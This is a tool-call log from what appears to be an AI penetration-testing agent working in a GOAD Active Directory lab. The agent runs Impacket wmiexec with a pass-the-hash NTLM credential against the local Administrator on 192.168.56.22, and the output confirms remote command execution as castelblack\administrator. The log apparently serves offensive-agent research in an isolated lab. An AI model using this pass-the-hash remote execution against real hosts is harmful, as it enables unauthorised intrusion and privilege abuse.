# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Call ID**: tool-call-cc09997bebbae310dbff801e
- **Identifier**: wmiexec_whoami

## Parameters

### Parsed Parameters (YAML)

``````````yaml
accepted-exit-codes: "0"
accepted_exit_codes: ""
command: 'cd /tmp/goad && timeout 90 python3 ~/.local/bin/wmiexec.py -hashes aad3b435b51404eeaad3b435b51404ee:dbd13e1c4e338284ac4e9874f7de6ef4 Administrator@192.168.56.22 ''whoami'' 2>&1 | grep -vi ''deprecat\|from cryptography\|RequestsDependency\|warnings.warn'' | tail -6; echo ''--- second: whoami /user ---''; timeout 90 python3 ~/.local/bin/wmiexec.py -hashes aad3b435b51404eeaad3b435b51404ee:dbd13e1c4e338284ac4e9874f7de6ef4 Administrator@192.168.56.22 ''whoami /user'' 2>&1 | grep -vi ''deprecat\|from cryptography\|RequestsDependency\|warnings.warn'' | tail -8'
runtime_id: 6719d9e0-2573-4905-a555-19d6d86a1a11
shell: ""
timeout: 240
``````````

## Execution Result Preview

``````````
RESULT:
{
  "accepted_exit_codes": [
    0
  ],
  "duration_ms": 6244,
  "exit_code": 0,
  "exit_code_accepted": true,
  "exit_code_available": true,
  "process_completed": true,
  "process_started": true,
  "shell": "bash",
  "termination_reason": "exit",
  "timed_out": false
}

OBSERVATIONS:
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 240 seconds timeout
[info] Stdout(stream):
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[*] SMBv3.0 dialect used
castelblack\administrator

--- second: whoami /user ---

[info] Stdout(stream):

USER INFORMATION
----------------

User Name                 SID                                         
========================= ============================================
castelblack\administrator S-1-5-21-1762700894-296361930-2293049804-500


[info] Process observation complete in 6244ms: exit_code=0, exit_code_available=true, accepted=true, timed_out=false


ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/baseline-GOAD/runtime/baseline-run-20261207-172530/aispace/1_session_20261207_03e77/task_plan-task58c36ec6-390f-4685-9ae2-da09c1809fb9_凭据获取与初始访问/tool_calls/6_bash_wmiexec_whoami/combined_output.txt
- result: /home/djx/Agent/graduation project/result/baseline-GOAD/runtime/baseline-run-20261207-172530/aispace/1_session_20261207_03e77/task_plan-task58c36ec6-390f-4685-9ae2-da09c1809fb9_凭据获取与初始访问/tool_calls/6_bash_wmiexec_whoami/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/baseline-GOAD/runtime/baseline-run-20261207-172530/aispace/1_session_20261207_03e77/task_plan-task58c36ec6-390f-4685-9ae2-da09c1809fb9_凭据获取与初始访问/tool_calls/6_bash_wmiexec_whoami/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/baseline-GOAD/runtime/baseline-run-20261207-172530/aispace/1_session_20261207_03e77/task_plan-task58c36ec6-390f-4685-9ae2-da09c1809fb9_凭据获取与初始访问/tool_calls/6_bash_wmiexec_whoami/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/baseline-GOAD/runtime/baseline-run-20261207-172530/aispace/1_session_20261207_03e77/task_plan-task58c36ec6-390f-4685-9ae2-da09c1809fb9_凭据获取与初始访问/tool_calls/6_bash_wmiexec_whoami/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/baseline-GOAD/runtime/baseline-run-20261207-172530/aispace/1_session_20261207_03e77/task_plan-task58c36ec6-390f-4685-9ae2-da09c1809fb9_凭据获取与初始访问/tool_calls/6_bash_wmiexec_whoami/result.json)
- [Manifest](/home/djx/Agent/graduation project/result/baseline-GOAD/runtime/baseline-run-20261207-172530/aispace/1_session_20261207_03e77/task_plan-task58c36ec6-390f-4685-9ae2-da09c1809fb9_凭据获取与初始访问/tool_calls/6_bash_wmiexec_whoami/manifest.json)
